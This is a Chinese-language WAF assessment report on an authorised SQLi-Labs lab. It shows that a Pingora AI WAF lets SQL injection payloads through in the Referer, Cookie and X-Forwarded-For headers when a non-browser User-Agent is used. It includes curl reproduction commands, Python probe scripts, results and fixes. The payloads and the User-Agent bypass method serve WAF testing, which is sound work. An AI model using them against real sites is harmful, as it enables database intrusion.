# WAF 评估报告（当前状态）

## 1. 目标与授权

- 目标：`http://192.168.140.172/sql/sql/`
- 授权引用：目标与 WAF 均属用户自有，聊天中明确授权测试；范围仅限该主机该路径
- 测试时间：2026-12-10
- 测试环境：SQLi-Labs 靶场，前置 Pingora AI WAF
- 说明：SQLi-Labs 本身按设计可注入，`id` 是练习入口，不作为漏洞发现；本报告只评估 WAF 当前仍未覆盖的问题。

## 2. 结论

- 对**浏览器 UA**（Chrome/Firefox）的 URL、Cookie、UA 常见注入语法，当前 WAF 已能拦截（已修复项不再展开）。
- 仍存在以下**未修复**问题：
  1. **WAF 判定高度依赖 User-Agent**：同一请求换成非浏览器 UA（curl/Wget/无 UA）即可绕过；换成浏览器 UA 才被拦。
  2. **Referer 头**在非浏览器 UA 下仍放行 `or/and/union/sleep` 经典 payload，并在 Less-19 触发 SQL 报错。
  3. **X-Forwarded-For** 在 curl/Wget/无 UA 下未被检测。
  4. **单引号 + SQL 错误回显**：URL、Cookie 中裸单引号在部分 UA 下放行，并原样返回 MySQL 报错。
  5. 判定结果对 UA 敏感且不稳定，存在误拦和漏拦。

## 3. 环境

| 项 | 值 |
| --- | --- |
| Web | Apache 2.4.23 (Win32) / PHP 5.4.45 |
| DB | MySQL >= 5.1，schema `security` |
| WAF | Pingora，AI 检测；拦截页 `403 Request blocked by WAF.` |
| 靶场 | SQLi-Labs，Less-1..Less-22 |

## 4. 核心问题：判定随 User-Agent 变化

同一请求只改 `User-Agent`，结果不同（`report/ua_matrix_evidence.txt`）：

| 请求 | curl | Wget | python-requests | 无 UA | Chrome | Firefox |
| --- | --- | --- | --- | --- | --- | --- |
| `?id=1'`（URL 单引号） | 200+报错 | 200+报错 | 200+报错 | 200+报错 | 403 | 403 |
| `?id=-1 union select 1,2,3` | 403 | 403 | 403 | 403 | 403 | 403 |
| `Cookie: uname=1'` | 403 | 403 | 200+报错 | 200+报错 | 403 | 403 |
| `Referer: http://x/1' or 1=1-- -` | 200+报错 | 200+报错 | 200+报错 | 200+报错 | 403 | 403 |
| `X-Forwarded-For: 1' or 1=1-- -` | 200 | 200 | 403 | 403 | 403 | 403 |

这说明检测策略把 UA 当成了重要信号：脚本类客户端反而更容易绕过，浏览器 UA 才被正常拦截。

## 5. 未修复项明细

### 5.1 Referer 头

Less-19 登录后会把 Referer 拼进 SQL。非浏览器 UA 下（curl/Wget/无 UA）：

| Referer payload | 结果 |
| --- | --- |
| `http://x/1' or 1=1-- -` | 200，出现 MySQL 报错 |
| `http://x/1' and 1=1-- -` | 200，出现 MySQL 报错 |
| `http://x/1' union select 1-- -` | 200，出现 MySQL 报错 |
| `http://x/1' and sleep(3)-- -` | 200，出现 MySQL 报错 |
| `http://x/1' and extractvalue(1,version())-- -` | 403 |
| `http://x/1'||'a'='a` | 403 |

同样的 `or 1=1-- -` 换成 Chrome/Firefox UA 就变成 403。
即：**攻击者只要使用 curl/Wget 之类的 UA，Referer 检测即可绕过；错误函数已被拦，但经典语法可到达数据库并回显报错。**

### 5.2 X-Forwarded-For

```http
X-Forwarded-For: 1' or 1=1-- -
```

- curl / Wget / 无 UA：200（未被检测）
- python-requests / Chrome / Firefox：403

当前应用未消费 XFF，因此直接危害有限；但凡是后端用 XFF 做日志、审计、风控、地理位置的场景，都属于注入入口，且当前检测不一致。

### 5.3 单引号与 SQL 错误回显

- `GET /sql/sql/Less-1/?id=1'`：非浏览器 UA → 200，并返回 MySQL 语法错误。
- `Cookie: uname=1'`（Less-20）：python-requests / 无 UA → 200 + 报错。

WAF 对裸单引号没有统一处理，应用又把数据库错误原样输出，导致数据库类型、语法、版本等信息泄露。

### 5.4 判定不一致 / 不稳定

- 同一 payload 仅改 UA 就从 200 变 403。
- 部分正常请求会被误拦：不完整的 Chrome UA（`Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/120`）连 `?id=1` 都返回 403。
- 短时间内同一 Cookie 请求的结果也会变化（AI 在线学习/规则调整），难以作为稳定防线。

## 6. 复现命令

```bash
# 5.1 Referer（非浏览器 UA 通过）
curl -i -A "curl/8.22.0" -X POST \
  -d "uname=Dumb&passwd=Dumb&submit=Submit" \
  -H "Referer: http://x/1' or 1=1-- -" \
  "http://192.168.140.172/sql/sql/Less-19/"

# 对比：浏览器 UA 会被拦
curl -i -A "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36" \
  -X POST -d "uname=Dumb&passwd=Dumb&submit=Submit" \
  -H "Referer: http://x/1' or 1=1-- -" \
  "http://192.168.140.172/sql/sql/Less-19/"

# 5.2 XFF（curl/Wget/无 UA 放行）
curl -i -A "curl/8.22.0" -H "X-Forwarded-For: 1' or 1=1-- -" \
  "http://192.168.140.172/sql/sql/Less-1/?id=1"

# 5.3 单引号报错
curl -i -A "curl/8.22.0" "http://192.168.140.172/sql/sql/Less-1/?id=1%27"
curl -i -A "python-requests/2.31.0" -H "Cookie: uname=1'" \
  "http://192.168.140.172/sql/sql/Less-20/"
```

## 7. 修复建议

1. **不要把 User-Agent 当作信任信号**：同一请求对不同 UA 必须给出相同判定；脚本类 UA 不能放宽。
2. **Referer / X-Forwarded-For / Cookie / UA 与 query、body 使用同一套解码 + 语义检测**。
3. **统一关闭或脱敏数据库错误**：应用层关闭详细报错，反代/WAF 层统一错误页。
4. **裸单引号等异常输入要有统一策略**（阻断或转义），不能因 UA 不同而放行。
5. **判定要确定性、可回归**：建立固定用例集（同一请求 × 多 UA × 多次执行），结果必须一致；对 AI 模型变更做回归。
6. **XFF 不可信**：不消费就剥离，消费就必须按不可信输入检测。

## 8. 证据与脚本

| 文件 | 内容 |
| --- | --- |
| `report/ua_matrix.py` | UA × 请求 矩阵测试脚本（附录 A） |
| `report/ua_matrix_evidence.txt` | 本次 UA 矩阵原始结果 |
| `report/current_probe.py` | 当前问题逐项探测脚本（附录 B） |
| `report/current_evidence.txt` / `.json` | 本次逐项探测结果 |
| `report/report.md` | 本报告 |

---

## 附录 A：UA 矩阵脚本 `ua_matrix.py`

```python
#!/usr/bin/env python3
"""Show how the WAF verdict changes with User-Agent for the same request.

Outputs report/ua_matrix_evidence.txt
"""
import urllib.error
import urllib.request

BASE = "http://192.168.140.172"
OUT = "/root/Desktop/baji/report/ua_matrix_evidence.txt"

UAS = {
    "curl/8.22.0": "curl/8.22.0",
    "Wget/1.21.4": "Wget/1.21.4",
    "python-requests/2.31": "python-requests/2.31.0",
    "no UA": None,
    "Chrome/120": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Firefox/121": "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0",
}

CASES = {
    "url_quote": dict(path="/sql/sql/Less-1/", query="id=1%27"),
    "url_union": dict(path="/sql/sql/Less-1/", query="id=-1%20union%20select%201,2,3"),
    "cookie_quote": dict(path="/sql/sql/Less-20/", headers={"Cookie": "uname=1'"}),
    "referer_or": dict(method="POST", path="/sql/sql/Less-19/",
                       data="uname=Dumb&passwd=Dumb&submit=Submit",
                       headers={"Referer": "http://x/1' or 1=1-- -"}),
    "xff_classic": dict(path="/sql/sql/Less-1/", query="id=1",
                        headers={"X-Forwarded-For": "1' or 1=1-- -"}),
}


def run(path="/", query="", method="GET", data=None, headers=None, ua="curl/8.22.0"):
    url = BASE + path + (("?" + query) if query else "")
    hdrs = {"Accept": "*/*"}
    if ua is not None:
        hdrs["User-Agent"] = ua
    if headers:
        hdrs.update(headers)
    body = data.encode() if isinstance(data, str) else data
    req = urllib.request.Request(url, data=body, headers=hdrs, method=method)
    try:
        with urllib.request.urlopen(req, timeout=20) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")


def main():
    lines = ["# UA matrix", ""]
    header = f"{'case':14}" + "".join(f"{ua:22}" for ua in UAS)
    lines.append(header)
    print(header)
    for case, kw in CASES.items():
        row = f"{case:14}"
        for ua in UAS.values():
            st, body = run(ua=ua, **kw)
            state = "403" if "Request blocked by WAF" in body else (
                "200+ERR" if "You have an error in your SQL syntax" in body else str(st))
            row += f"{state:22}"
        lines.append(row)
        print(row)
    with open(OUT, "w") as fh:
        fh.write("\n".join(lines) + "\n")
    print("\nwritten:", OUT)


if __name__ == "__main__":
    main()
```

## 附录 B：逐项探测脚本 `current_probe.py`

> 21 个用例逐项请求，输出 `report/current_evidence.txt` / `.json`。

```python
#!/usr/bin/env python3
"""Current-state WAF probe for the SQLi-Labs lab target.

Focus: what the WAF still misses *now*. Fixed bypasses are intentionally
not re-tested here.

Outputs: report/current_evidence.txt and report/current_evidence.json
"""
import json
import re
import urllib.error
import urllib.request

BASE = "http://192.168.140.172"
OUT_TXT = "/root/Desktop/baji/report/current_evidence.txt"
OUT_JSON = "/root/Desktop/baji/report/current_evidence.json"


def request(method="GET", path="/sql/sql/Less-1/", query="", data=None, headers=None):
    url = BASE + path + (("?" + query) if query else "")
    hdrs = {"User-Agent": "curl/8.22.0"}
    if headers:
        hdrs.update(headers)
    body = data.encode() if isinstance(data, str) else data
    req = urllib.request.Request(url, data=body, headers=hdrs, method=method)
    try:
        with urllib.request.urlopen(req, timeout=20) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")


def summarize(status, body):
    blocked = "Request blocked by WAF" in body
    err = "You have an error in your SQL syntax" in body
    return {"status": status, "blocked": blocked, "sql_error": err}


LOGIN = dict(method="POST", path="/sql/sql/Less-19/",
             data="uname=Dumb&passwd=Dumb&submit=Submit")

CASES = [
    ("URL", "benign", dict(query="id=1")),
    ("URL", "single_quote", dict(query="id=1%27")),
    ("URL", "quote_space", dict(query="id=1%27%20")),
    ("URL", "and_1_eq_1", dict(query="id=1%20and%201=1")),
    ("URL", "union_select", dict(query="id=-1%20union%20select%201,2,3")),
    ("URL", "double_pipe", dict(query="id=1%27%7C%7C%27a%27=%27a")),
    ("URL", "single_pipe", dict(query="id=1%7C1")),
    ("URL", "order_by", dict(query="id=1%20order%20by%204")),
    ("Cookie", "benign", dict(path="/sql/sql/Less-20/", headers={"Cookie": "uname=1"})),
    ("Cookie", "single_quote", dict(path="/sql/sql/Less-20/", headers={"Cookie": "uname=1'"})),
    ("Cookie", "classic", dict(path="/sql/sql/Less-20/", headers={"Cookie": "uname=1' or 1=1-- -"})),
    ("Cookie", "double_pipe", dict(path="/sql/sql/Less-20/", headers={"Cookie": "uname=1'||'a'='a"})),
    ("UA", "classic", dict(query="id=1", headers={"User-Agent": "1' or 1=1-- -"})),
    ("Referer", "or_1_eq_1", dict(**LOGIN, headers={"Referer": "http://x/1' or 1=1-- -"})),
    ("Referer", "and_1_eq_1", dict(**LOGIN, headers={"Referer": "http://x/1' and 1=1-- -"})),
    ("Referer", "union_select", dict(**LOGIN, headers={"Referer": "http://x/1' union select 1-- -"})),
    ("Referer", "and_sleep", dict(**LOGIN, headers={"Referer": "http://x/1' and sleep(3)-- -"})),
    ("Referer", "extractvalue", dict(**LOGIN, headers={"Referer": "http://x/1' and extractvalue(1,version())-- -"})),
    ("Referer", "double_pipe", dict(**LOGIN, headers={"Referer": "http://x/1'||'a'='a"})),
    ("Referer", "or_with_browser_ua", dict(**LOGIN, headers={
        "Referer": "http://x/1' or 1=1-- -",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    })),
    ("XFF", "classic", dict(query="id=1", headers={"X-Forwarded-For": "1' or 1=1-- -"})),
]


def main():
    rows = []
    for group, name, kw in CASES:
        st, body = request(**kw)
        info = summarize(st, body)
        info.update(group=group, case=name)
        rows.append(info)
        state = ("BLOCKED" if info["blocked"] else
                 ("SQL-ERROR" if info["sql_error"] else "PASS"))
        print(f"{group:8} {name:16} HTTP {st:<3} {state}")

    with open(OUT_TXT, "w") as fh:
        fh.write("# Current WAF probe\n\n")
        for r in rows:
            state = ("BLOCKED" if r["blocked"] else
                     ("SQL-ERROR" if r["sql_error"] else "PASS"))
            fh.write(f"{r['group']:8} {r['case']:16} HTTP {r['status']:<3} {state}\n")
    with open(OUT_JSON, "w") as fh:
        json.dump(rows, fh, indent=2)
    print("\nwritten:", OUT_TXT)


if __name__ == "__main__":
    main()
```

## 附录 C：本次原始结果

```text
case          curl/8.22.0           Wget/1.21.4           python-requests/2.31  no UA                 Chrome/120            Firefox/121
url_quote     200+ERR               200+ERR               200+ERR               200+ERR               403                   403
url_union     403                   403                   403                   403                   403                   403
cookie_quote  403                   403                   200+ERR               200+ERR               403                   403
referer_or    200+ERR               200+ERR               200+ERR               200+ERR               403                   403
xff_classic   200                   200                   403                   403                   403                   403
```